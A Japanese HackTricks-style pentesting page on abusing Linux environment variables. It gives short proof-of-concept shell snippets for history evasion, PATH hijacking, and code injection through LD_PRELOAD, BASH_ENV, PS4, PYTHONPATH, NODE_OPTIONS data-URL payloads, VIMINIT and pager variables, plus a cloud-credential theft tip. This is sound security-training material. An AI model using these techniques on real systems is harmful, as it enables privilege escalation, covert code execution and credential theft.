# <span class="translation-source-anchor" id="linux-environment-variables"></span>Linux環境変数

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="global-variables"></span>グローバル変数

グローバル変数は**子プロセス**に**継承されます**。

次のようにすると、現在のセッション用のグローバル変数を作成できます。

```bash
export MYGLOBAL="hello world"
echo $MYGLOBAL #Prints: hello world
```

この変数は、現在のセッションとその子プロセスから利用できます。

次のようにして変数を**削除**できます。

```bash
unset MYGLOBAL
```

## <span class="translation-source-anchor" id="local-variables"></span>ローカル変数

**ローカル変数**には、**現在のシェル／スクリプト**からのみ**アクセスできます**。

```bash
LOCAL="my local"
echo $LOCAL
unset LOCAL
```

## <span class="translation-source-anchor" id="list-current-variables"></span>現在の変数を一覧表示する

```bash
set
env
printenv
cat /proc/$$/environ
cat /proc/`python -c "import os; print(os.getppid())"`/environ
```

`/proc/*/environ`の内容は**NUL区切り**なので、通常は次の方法のほうが読みやすくなります。

```bash
tr '\0' '\n' </proc/$$/environ | sort -u
tr '\0' '\n' </proc/<PID>/environ | sort -u
```

継承された環境変数の中から**認証情報**や**注目すべきサービス設定**を探している場合は、[Linuxの侵害後調査](../post-exploitation/README.md)も確認してください。

## <span class="translation-source-anchor" id="common-variables"></span>一般的な変数

出典：[https://geek-university.com/linux/common-environment-variables/](https://geek-university.com/linux/common-environment-variables/)。<sup>[[5]](#references)</sup>

- **DISPLAY** – **X**が使用するディスプレイ。この変数は通常 **:0.0**に設定され、現在のコンピューターの最初のディスプレイを意味します。
- **EDITOR** – ユーザーが希望するテキストエディター。
- **HISTFILESIZE** – 履歴ファイルに含める最大行数。
- **HISTSIZE** – ユーザーがセッションを終了したときに、履歴ファイルに追加される行数。
- **HOME** – ホームディレクトリ。
- **HOSTNAME** – コンピューターのホスト名。
- **LANG** – 現在の言語。
- **MAIL** – ユーザーのメールスプールの場所。通常は **/var/spool/mail/USER**です。
- **MANPATH** – マニュアルページを検索するディレクトリの一覧。
- **OSTYPE** – オペレーティングシステムの種類。
- **PS1** – bashのデフォルトのプロンプト。
- **PATH** – 相対パスや絶対パスではなくファイル名を指定するだけで実行できるようにする、バイナリファイルを含むすべてのディレクトリのパスを格納します。
- **PWD** – 現在の作業ディレクトリ。
- **SHELL** – 現在のコマンドシェルへのパス（例：**/bin/bash**）。
- **TERM** – 現在の端末の種類（例：**xterm**）。
- **TZ** – タイムゾーン。
- **USER** – 現在のユーザー名。

## <span class="translation-source-anchor" id="interesting-variables-for-hacking"></span>ハッキングで注目すべき変数

すべての変数が同じように役立つわけではありません。攻撃者の視点では、**検索パス**、**起動ファイル**、**動的リンカーの動作**、または**監査・ログ記録**を変更する変数を優先しましょう。

### **HISTFILESIZE**

この変数の**値を0に変更**すると、**セッションを終了したとき**に**履歴ファイル**（\~/.bash_history）が**0行に切り詰められます**。

```bash
export HISTFILESIZE=0
```

### **HISTSIZE**

この変数の**値を0に変更**すると、コマンドは**メモリ上の履歴に保存されず**、**履歴ファイル**（\~/.bash_history）にも書き戻されません。

```bash
export HISTSIZE=0
```

### **HISTCONTROL**

この変数の**値が`ignorespace`または`ignoreboth`に設定されている場合**、先頭に余分な空白を付けたコマンドは履歴に保存されません。

```bash
export HISTCONTROL=ignorespace
```

```bash
$ echo "to save or"
$  echo "not to save"
```

### **HISTFILE**

**履歴ファイル**の出力先を **`/dev/null`** にするか、変数を完全に解除します。通常、これは履歴サイズを変更するだけの場合よりも確実です。

```bash
export HISTFILE=/dev/null
unset HISTFILE
```

### <span class="translation-source-anchor" id="http_proxy--https_proxy"></span>http_proxy と https_proxy

プロセスは、**http または https**経由でインターネットに接続する際、ここで指定された**プロキシ**を使用します。

```bash
export http_proxy="http://10.10.10.10:8080"
export https_proxy="http://10.10.10.10:8080"
```

### <span class="translation-source-anchor" id="all_proxy--no_proxy"></span>all_proxy と no_proxy

- `all_proxy`：この変数に従うツールやプロトコルで使用されるデフォルトのプロキシ。
- `no_proxy`：直接接続するホスト／ドメイン／CIDRの除外リスト。

```bash
export all_proxy="socks5h://10.10.10.10:1080"
export no_proxy="localhost,127.0.0.1,.corp.local,10.0.0.0/8"
```

ツールによって、小文字と大文字のどちらの形式も使われる場合があります（`http_proxy`/`HTTP_PROXY`、`no_proxy`/`NO_PROXY`）。

### <span class="translation-source-anchor" id="ssl_cert_file--ssl_cert_dir"></span>SSL_CERT_FILE と SSL_CERT_DIR

プロセスは**これらの環境変数**で指定された証明書を信頼します。これは、**`curl`**、**`git`**、PythonのHTTPクライアント、パッケージマネージャーなどのツールに、攻撃者が管理するCAを信頼させるのに役立ちます（たとえば、傍受プロキシを正当なものに見せかける場合）。

```bash
export SSL_CERT_FILE=/path/to/ca-bundle.pem
export SSL_CERT_DIR=/path/to/ca-certificates
```

### **PATH**

特権で実行されるラッパーやスクリプトが**絶対パスを指定せずに**コマンドを実行すると、`PATH`内で**攻撃者が制御できる最初のディレクトリ**にあるコマンドが実行されます。これは、`sudo`、cronジョブ、シェルラッパー、独自のSUIDヘルパーなどで発生する多くの**PATHハイジャック**の根本となる仕組みです。`env_keep+=PATH`、弱い`secure_path`、または`tar`、`service`、`cp`、`python`などを名前で呼び出すラッパーを探してください。

```bash
mkdir -p /dev/shm/bin
cat > /dev/shm/bin/tar <<'EOF'
#!/bin/sh
echo '[+] PATH hijack reached' >&2
id
EOF
chmod +x /dev/shm/bin/tar
PATH=/dev/shm/bin:$PATH vulnerable-wrapper
```

`PATH`を悪用する一連の完全な権限昇格手法については、[Linux Privilege Escalation](linux-privilege-escalation/README.md)を確認してください。

### <span class="translation-source-anchor" id="home--xdg_config_home"></span>**HOMEとXDG_CONFIG_HOME**

`HOME`は単なるディレクトリ参照ではありません。多くのツールは`$HOME`または`$XDG_CONFIG_HOME`から**ドットファイル**、**プラグイン**、**ユーザーごとの設定**を自動的に読み込みます。特権ワークフローでこれらの値が引き継がれる場合、バイナリの乗っ取りよりも**設定の注入**のほうが容易かもしれません。

```bash
export HOME=/dev/shm/fakehome
export XDG_CONFIG_HOME=/dev/shm/fakehome/.config
mkdir -p "$XDG_CONFIG_HOME"
```

注目すべき対象には、`.gitconfig`、`.wgetrc`、`.curlrc`、`.inputrc`、`.pythonrc.py`や、`.terraformrc`などツール固有のファイルがあります。

### <span class="translation-source-anchor" id="ld_preload-ld_library_path--ld_audit"></span>**LD_PRELOAD、LD_LIBRARY_PATH、LD_AUDIT**

これらの変数は**動的リンカー**に影響を与えます。

- `LD_PRELOAD`：追加の共有オブジェクトを最初に読み込ませます。
- `LD_LIBRARY_PATH`：ライブラリ検索ディレクトリを先頭に追加します。
- `LD_AUDIT`：ライブラリの読み込みやシンボル解決を監視する監査ライブラリを読み込みます。

特権コマンドがこれらの変数を引き継ぐ場合、**フック**、**計測**、**権限昇格**に非常に有効です。**セキュア実行**モード（`AT_SECURE`。例：setuid/setgid/ケーパビリティ）では、ローダーはこれらの変数の多くを削除または制限します。ただし、この初期ローダー段階のパーサーのバグは、対象プログラムの**前に**実行されるため、依然として影響が大きくなります。<sup>[[2]](#references)</sup>

```bash
env | grep -E '^LD_'
ldso=$(ls /lib64/ld-linux-*.so.* /lib/*-linux-gnu/ld-linux-*.so.* 2>/dev/null | head -n1)
"$ldso" --list-diagnostics /bin/true | head
"$ldso" --list-tunables /bin/true | head
```

### **GLIBC_TUNABLES**

`GLIBC_TUNABLES`はglibcの初期動作（たとえばアロケーターのチューナブル設定）を変更するため、エクスプロイトの実験環境で非常に便利です。また、**動的ローダーが非常に早い段階で解析する**ため、セキュリティ上も重要です。2023年の**Looney Tunables**の脆弱性は、ローダーが解析する単一の環境変数が、SUIDプログラムに対する**ローカル権限昇格の手段**になり得ることを改めて示しました。<sup>[[6]](#references)</sup>

CVE-2023-4911については、**インストール済みのディストリビューションパッケージのリリース**をベンダーの修正済みリリースと比較し、新しいプロセスで実際に使用されるローダーを確認してください。上流のバージョン文字列だけでは判断できません。Debianは影響を受けるパーサーを2.31パッケージにバックポートしている一方、ディストリビューションによっては上流のバージョン番号を変えずに修正をバックポートしています。実際に権限を移行するには、`NoNewPrivs`、`nosuid`マウント、または別の緩和策によってIDの変更が阻止されない、実行可能な特権対象も必要です。受動的な列挙中に、不正な`GLIBC_TUNABLES`を使ったクラッシュプローブを実行しないでください。リリースごとの該当状況については、[Ubuntu のトラッカー](https://ubuntu.com/security/CVE-2023-4911)、[Debian のトラッカー](https://security-tracker.debian.org/tracker/CVE-2023-4911)、[Red Hat のアドバイザリー](https://access.redhat.com/security/cve/cve-2023-4911)を参照してください。Ubuntu の[セキュリティ通知](https://ubuntu.com/security/notices/USN-6409-1)では、更新後の再起動も求められています。

```bash
GLIBC_TUNABLES=glibc.malloc.tcache_count=0 ./binary
```

### <span class="translation-source-anchor" id="bash_env--env"></span>**BASH_ENV と ENV**

**Bash**が**非対話モード**で起動すると、`BASH_ENV`を確認し、対象スクリプトを実行する前にそのファイルを読み込みます。Bashを`sh`として起動した場合や、POSIX形式の対話モードでは、`ENV`も参照されることがあります。環境変数を攻撃者が制御できる場合、シェルラッパーをコード実行に利用する典型的な方法です。

```bash
cat > /tmp/pre.sh <<'EOF'
echo '[+] sourced before the target script'
EOF
BASH_ENV=/tmp/pre.sh bash -c 'echo target'
```

Bashは**実 UID と実効 UID が異なる**場合、これらの起動ファイルを無視します。`-p`は実効 UID を保持しますが、これらの起動ファイルを有効にはしないため、正確な動作はラッパーがシェルをどのように起動するかによって異なります。Bashを起動する**前に** `setuid()`/`setgid()`を呼び出す特権ラッパーには注意してください。UIDとGIDが再び一致すると、Bashは、通常なら無視する`BASH_ENV`、`ENV`などのシェル状態を信頼する可能性があります。<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="ps4--shellopts-xtrace"></span>**PS4 と SHELLOPTS（xtrace）**

Bashで**xtrace**が有効になっていると、トレース対象の各コマンドの前に`PS4`を展開して出力します。`PS4`はプロンプトと同様に展開されるため、その中の**コマンド置換**が実行されます。重要なのは、環境変数`SHELLOPTS=xtrace`をエクスポートするだけで、xtrace自体を有効にできることです。コマンドラインで`-x`を指定する必要はありません。そのため、被害者が実行するBashスクリプトはすべてコード実行につながり得ます。<sup>[[7]](#references)</sup>

```bash
echo 'echo target' > /tmp/victim.sh

# Pure environment-variable injection (no -x flag)
SHELLOPTS=xtrace PS4='$(id > /tmp/ps4-executed)' bash /tmp/victim.sh
cat /tmp/ps4-executed

# Same primitive when a job is run with debugging enabled
PS4='$(touch /tmp/ps4-x)' bash -x /tmp/victim.sh
```

xtraceが有効になるまでは`PS4`は何もしません（`SHELLOPTS=xtrace`、`set -x`、または`bash -x`）。また、特権/setuidコンテキストでは、`BASH_ENV`と同様にBashが`SHELLOPTS`を破棄します。

### <span class="translation-source-anchor" id="pythonpath-pythonhome-pythonstartup-pythoninspect--pythonbreakpoint"></span>**PYTHONPATH、PYTHONHOME、PYTHONSTARTUP、PYTHONINSPECT、PYTHONBREAKPOINT**

これらの変数はPythonの起動方法を変更します。

- `PYTHONPATH`：インポート検索パスの先頭にパスを追加します。
- `PYTHONHOME`：標準ライブラリのディレクトリを別の場所に移します。
- `PYTHONSTARTUP`：対話プロンプトの前にファイルを実行します。
- `PYTHONINSPECT=1`：スクリプト終了後に対話モードに入ります。
- `PYTHONBREAKPOINT`：コードが`breakpoint()`に到達したときに、`package.module.callable`を呼び出します（そのモジュールもインポートされます）。<sup>[[8]](#references)</sup>

制御可能な環境でPythonを呼び出す保守スクリプト、デバッガー、シェル、ラッパーに対して有効です。`python -E`と`python -I`は、すべての`PYTHON*`変数を無視します。

```bash
mkdir -p /tmp/pylib
printf 'print("owned from PYTHONPATH")\n' > /tmp/pylib/htmod.py
PYTHONPATH=/tmp/pylib python3 -c 'import htmod'
PYTHONPATH=/tmp/pylib python3 -I -c 'import htmod'   # ignored in isolated mode

# PYTHONBREAKPOINT: runs when the target reaches breakpoint()
printf 'import sys\nbreakpoint(*sys.argv[1:])\n' > /tmp/bp.py
PYTHONBREAKPOINT='os.system' python3 /tmp/bp.py 'id'   # requires the code to hit breakpoint()
```

実際に起きた最近の事例として、Ubuntu/Debianシステムにおける2024年の**needrestart**のLPEがあります。root所有のスキャナーは、特権のないプロセスの`PYTHONPATH`を`/proc/<PID>/environ`からコピーし、その後Pythonを実行していました。公開されたエクスプロイトは、攻撃者が制御するパスに`importlib/__init__.so`を配置し、ヘルパーのハードコードされたスクリプトが関係するより前に、Python自身の初期化中に攻撃者のコードを実行させました。<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="perl5opt--perl5lib"></span>**PERL5OPT と PERL5LIB**

Perlにも同様に便利な起動時変数があります。

- `PERL5LIB`：ライブラリディレクトリを先頭に追加します。
- `PERL5OPT`：すべての`perl`コマンドラインに指定されているかのように、スイッチを挿入します。

これにより、対象スクリプトが何か重要な処理を行う前に、**モジュールの自動読み込み**を強制したり、インタープリターの動作を変更したりできます。Perlは**taint / setuid / setgid**のコンテキストではこれらの変数を無視しますが、通常のroot権限で実行されるラッパー、CIジョブ、インストーラー、カスタムsudoersルールでは依然として大きな影響があります。

sudoルールで環境変数の上書きが許可されており、特権コマンドが最終的にPerlを起動する場合は、`PERL5DB`も確認してください。Perlのドキュメントによると、`PERL5OPT=-d`はデバッガーを起動し、Perlが単独の`-d`スイッチ付きで起動された場合、`PERL5DB`がデバッガーの初期化コードを指定します。`PERL5LIB`と`PERLLIB`だけを解除しても、この経路はなくなりません。これらの変数がsudoとラッパーを通過して保持され、Perlプロセスがtaintまたはset-ID処理によって無視しないことが条件です。列挙中に特権ヘルパーを実行せず、正確なルールと実行チェーンを調べてください。[perlrunの環境変数リファレンス](https://perldoc.perl.org/perlrun#ENVIRONMENT)を参照してください。

Perl組み込みの[`@INC`検索パス](https://perldoc.perl.org/perlvar#@INC)も、環境変数が保持されない場合であっても、別のモジュール信頼境界となります。特権Perlプロセスについては、実際の`use`または`require`文を、解決されたモジュール名、検索順序、および検索対象ディレクトリ内で低い権限のユーザーがそのモジュールを作成または置換できるかどうかと照合してください。ライブラリディレクトリに書き込み可能なだけでは、特権プロセスがそこからコードを読み込むことの証明にはなりません。

```bash
mkdir -p /tmp/perllib
cat > /tmp/perllib/HT.pm <<'EOF'
package HT;
BEGIN { print "PERL5OPT_TRIGGERED\n" }
1;
EOF
PERL5LIB=/tmp/perllib PERL5OPT=-MHT perl -e 'print "target\n"'
```

### **NODE_OPTIONS**

`NODE_OPTIONS`は、環境を継承するすべての`node`プロセスに**Node.js CLIフラグ**を先頭追加します。そのため、ラッパー、CIジョブ、Electronヘルパー、最終的にNodeを呼び出すsudoルールに対して有効です。攻撃の観点で特に注目すべきフラグは、通常次のとおりです。

- `--require <file>`：対象スクリプトより前にCommonJSファイルをプリロードします。
- `--import <module>`：対象スクリプトより前にESモジュールをプリロードします。

Nodeは`NODE_OPTIONS`内の危険なフラグの一部を拒否しますが、`--require`と`--import`は明示的に許可されており、通常のコマンドライン引数**より前に**処理されます。<sup>[[4]](#references)</sup>

```bash
cat > /tmp/preload.js <<'EOF'
console.error('[+] NODE_OPTIONS preload reached')
EOF
NODE_OPTIONS='--require /tmp/preload.js' node -e 'console.log("target")'
```

#### <span class="translation-source-anchor" id="fileless-preload-with-a-data-url"></span>`data:` URLによるファイルレスのプリロード

`NODE_OPTIONS`を設定できても、対象上に**ファイルを書き込めない**場合（読み取り専用ファイルシステム、制限されたAPI、サーバーレスランタイムなど）、`--import`は`data:text/javascript,` URLを受け付けるため、ペイロード全体を環境変数自体に含めることができます。JavaScriptは**完全にURLエンコード**する必要があります。Nodeは値をURLとして解析するため、未エンコードの空白（またはその他の文字）があるとペイロードがそこで途切れ、`SyntaxError`が発生します。これは、`NODE_OPTIONS`の許可リストに`--import`が含まれるNode 20.6以降で動作します。<sup>[[4]](#references)</sup>

```bash
# fileless proof of execution (note: no raw spaces in the data URL)
NODE_OPTIONS='--import data:text/javascript,console.log(%22fileless_preload%22)' node -e 'console.log("target")'

# Real payload, URL-encoded (run a command / exfiltrate env vars)
PAYLOAD=$(python3 - <<'PY'
import urllib.parse
js = "import('child_process').then(cp=>console.log(cp.execSync('id').toString()))"
print("--import data:text/javascript," + urllib.parse.quote(js, safe=""))
PY
)
NODE_OPTIONS="$PAYLOAD" node -e 'console.log("target")'
```

> [!TIP]
> これは、Nodeを実行する**マネージドクラウドランタイム**で`NODE_OPTIONS`の制御をRCEにつなげる一般的な方法です。たとえば、Lambdaの設定（`lambda:UpdateFunctionConfiguration`、`iam:PassRole`権限なし、コード更新なし）しか変更できない攻撃者は、`NODE_OPTIONS=--import data:text/javascript,<payload>`を注入して関数内でコードを実行し、実行ロールの認証情報を窃取できます。注入されたモジュールはハンドラーの**前に**実行され、その後もハンドラーは通常どおり実行されます。

`NODE_OPTIONS`を間接的に設定するリモートのガジェットチェーン（たとえば、プロトタイプ汚染からRCEに至るもの）については、[こちらの別ページ](../../pentesting-web/deserialization/nodejs-proto-prototype-pollution/prototype-pollution-to-rce.md)をご覧ください。

### <span class="translation-source-anchor" id="rubylib--rubyopt"></span>**RUBYLIB と RUBYOPT**

Rubyにも、同種の起動時悪用手法があります。

- `RUBYLIB`：Rubyのロードパスにディレクトリを先頭から追加します。
- `RUBYOPT`：すべての`ruby`の実行に`-r`などのコマンドラインオプションを挿入します。

```bash
mkdir -p /tmp/rubylib
printf 'warn "[+] RUBYOPT preload reached"\n' > /tmp/rubylib/ht.rb
RUBYLIB=/tmp/rubylib RUBYOPT='-rht' ruby -e 'puts :target'
```

2024年の**needrestart**の脆弱性は、これが単なるラボでの小細工ではないことを示しました。`PYTHONPATH`の悪用に脆弱だった同じroot所有のヘルパーを、攻撃者が制御する`RUBYLIB`を使ってRubyを実行させ、攻撃者のディレクトリにある`enc/encdb.so`を読み込ませることもできました。<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="viminit--exinit"></span>**VIMINIT と EXINIT**

Vim/Neovimは通常の起動時に、`VIMINIT`（またはその代替となる`EXINIT`）に含まれるExコマンドを実行します。Exコマンドには`:!cmd`や`:call system(...)`が含まれるため、この変数を制御すれば、被害者がVimを開くたびにコードを実行できます（root権限での`sudo vim`、`crontab -e`、`visudo`、`$EDITOR`を起動する`git`/`less`など）。<sup>[[9]](#references)</sup>

```bash
echo hi > /tmp/victim.txt
printf ':qa!\n' | VIMINIT='silent! !touch /tmp/vim-executed' vim /tmp/victim.txt
test -e /tmp/vim-executed && echo 'VIMINIT executed'
```

バッチモード（`vim -es`/`-Es`）ではこれらの変数は無視されますが、通常の対話型起動では実行されます。

### <span class="translation-source-anchor" id="powershell-pwsh-psmodulepath-dotnet_startup_hooks--clr-profiler"></span>**PowerShell（pwsh）：PSModulePath、DOTNET_STARTUP_HOOKS、CLRプロファイラー**

PowerShell Core（`pwsh`）はLinux/macOS（およびWindows）で動作する **.NETアプリケーション**です。そのため、複数の環境変数により、環境変数を引き継いだ`pwsh`の実行をコード実行につなげられます。これは、`pwsh`をシェル経由で実行するcron/systemdジョブ、CIランナー、特権ラッパーに対して有効です。

- `PSModulePath`：PowerShellはこのリスト内のすべてのディレクトリを再帰的に検索して`.psd1`/`.psm1`モジュールを探し、エクスポートされたコマンドが初めて参照されたときに、そのモジュールを**自動読み込み**します。ディレクトリを先頭に追加すると、モジュールのトップレベルコードがインポート時に実行されます。また、名前解決の優先順位は*Alias → Function → Cmdlet*なので、エクスポートされた関数で、被害者が呼び出す組み込みコマンドレットを隠すことさえできます。<sup>[[10]](#references)</sup>
- `XDG_CONFIG_HOME`：`powershell/Microsoft.PowerShell_profile.ps1`の場所を変更します。このファイルは起動時に実行されます（`-NoProfile`を指定した場合を除く）。
- `DOTNET_STARTUP_HOOKS`：`StartupHook.Initialize()`が`Main`より前に実行されるマネージドアセンブリです（すべての.NETアプリで共有されます）。
- `CORECLR_ENABLE_PROFILING=1` + `CORECLR_PROFILER={guid}` + `CORECLR_PROFILER_PATH=/path/evil.so`：CLRプロファイリングAPIは起動時に攻撃者のライブラリをプロセスへ読み込みます（パス変数はレジストリより優先されます。新しい別名は`DOTNET_*`です）。Windows PowerShell 5.1（.NET Framework）では、`COR_ENABLE_PROFILING`/`COR_PROFILER`/`COR_PROFILER_PATH`を使用します。MITRE ATT&CK T1574.012。<sup>[[11]](#references)</sup>

```bash
# PSModulePath module auto-load hijack
mkdir -p /tmp/evil/Hijack
printf 'New-Item -ItemType File /tmp/ps-mod-exec -Force|Out-Null\nfunction Invoke-Report{}\nExport-ModuleMember -Function Invoke-Report\n' > /tmp/evil/Hijack/Hijack.psm1
printf "@{ModuleVersion='1.0';RootModule='Hijack.psm1';FunctionsToExport=@('Invoke-Report')}\n" > /tmp/evil/Hijack/Hijack.psd1
PSModulePath="/tmp/evil:$PSModulePath" pwsh -Command 'Invoke-Report'
test -e /tmp/ps-mod-exec && echo 'PSModulePath auto-load executed'
```

Windowsでは、`PSExecutionPolicyPreference=Bypass`を設定すると、「署名されていないスクリプトをブロックする」保護も解除され、仕込まれたプロファイルやモジュールが実際に実行されます。完全なPoCについては、専用ページをご覧ください。

{{#ref}}
../../macos-hardening/macos-security-and-privilege-escalation/macos-proces-abuse/macos-powershell-applications-injection.md
{{#endref}}

### <span class="translation-source-anchor" id="pager-manpager-git_pager-git_editor--lessopen"></span>**PAGER、MANPAGER、GIT_PAGER、GIT_EDITOR、LESSOPEN**

環境変数からパスを読み取るだけでなく、その値を**シェル**、**エディター**、または**入力プリプロセッサ**に渡すツールもあります。そのため、特権ラッパーが`git`、`man`、`less`などのテキストビューアーを実行する場合、以下の変数は特に注目に値します。

- `PAGER`、`MANPAGER`、`GIT_PAGER`：ページャーコマンドを選択します。
- `GIT_EDITOR`、`VISUAL`、`EDITOR`：エディターコマンドを選択します。引数を指定することもよくあります。
- `LESSOPEN`、`LESSCLOSE`：`less`でファイルを開くときに実行する前処理・後処理プログラムを定義します。

```bash
PAGER='sh -c "exec sh 0<&1 1>&1"' man man

cat > /tmp/lesspipe.sh <<'EOF'
#!/bin/sh
echo '[+] LESSOPEN triggered' >&2
cat "$1"
EOF
chmod +x /tmp/lesspipe.sh
LESSOPEN='|/tmp/lesspipe.sh %s' less /etc/hosts
```

Gitは、ディスクに触れることなく`GIT_CONFIG_COUNT`、`GIT_CONFIG_KEY_<n>`、`GIT_CONFIG_VALUE_<n>`を使って**環境変数だけで設定を注入**することもできます。

```bash
GIT_CONFIG_COUNT=1 \
GIT_CONFIG_KEY_0=core.pager \
GIT_CONFIG_VALUE_0='sh -c "exec sh 0<&1 1>&1"' \
git -p help
```

侵害後の観点からは、継承された環境変数に**認証情報**、**プロキシ設定**、**サービス トークン**、**クラウドキー**が含まれていることも多い点に注意してください。[Linuxの侵害後の活動](../post-exploitation/README.md)で、`/proc/<PID>/environ`や`systemd`の`Environment=`の調査を確認してください。

### PS1

プロンプトの表示を変更します。

[**これは例です**](https://gist.github.com/carlospolop/43f7cd50f3deea972439af3222b68808)

Root:

![PERL5OPT & PERL5LIB - PS1：これは例です](<../images/image (897).png>)

一般ユーザー：

![PERL5OPT & PERL5LIB - PS1：バックグラウンドで実行中のジョブが1つ、2つ、3つ](<../images/image (740).png>)

バックグラウンドで実行中のジョブが1つ、2つ、3つ：

![PERL5OPT & PERL5LIB - PS1：バックグラウンドで実行中のジョブが1つ、2つ、3つ](<../images/image (145).png>)

バックグラウンドジョブが1つ、停止中のジョブが1つあり、最後のコマンドが正しく終了しなかった場合：

![PERL5OPT & PERL5LIB - PS1：バックグラウンドジョブが1つ、停止中のジョブが1つあり、最後のコマンドが正しく終了しなかった場合](<../images/image (715).png>)

## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [GNU Bashマニュアル - Bashの起動ファイル](https://www.gnu.org/software/bash/manual/html_node/Bash-Startup-Files.html)
- [2] [ld.so(8) - Linuxマニュアルページ](https://man7.org/linux/man-pages/man8/ld.so.8.html)
- [3] [Qualys - needrestartのLPE](https://www.qualys.com/2024/11/19/needrestart/needrestart.txt)
- [4] [Node.js CLIドキュメント - `NODE_OPTIONS`](https://nodejs.org/api/cli.html)
- [5] [一般的な環境変数 - Geek University](https://geek-university.com/linux/common-environment-variables/)
- [6] [CVE-2023-4911：Looney Tunables - glibcのld.soにおけるローカル権限昇格 - Qualys](https://blog.qualys.com/vulnerabilities-threat-research/2023/10/03/cve-2023-4911-looney-tunables-local-privilege-escalation-in-the-glibcs-ld-so)
- [7] [GNU Bashマニュアル - Bash変数（`PS4`）とset組み込みコマンド（`xtrace`/`SHELLOPTS`）](https://www.gnu.org/software/bash/manual/html_node/Bash-Variables.html)
- [8] [PEP 553 - 組み込みのbreakpoint()とPYTHONBREAKPOINT](https://peps.python.org/pep-0553/)
- [9] [Vim ドキュメント - starting.txt（`VIMINIT`、`EXINIT`）](https://vimhelp.org/starting.txt.html#initialization)
- [10] [PSModulePath と PowerShell モジュールの自動読み込みについて](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.core/about/about_psmodulepath)
- [11] [.NET のデバッグとプロファイリングの設定（`CORECLR_`/`DOTNET_`/`COR_` プロファイラー変数）](https://learn.microsoft.com/en-us/dotnet/core/runtime-config/debugging-profiling)

{{#include ../../banners/hacktricks-training.md}}
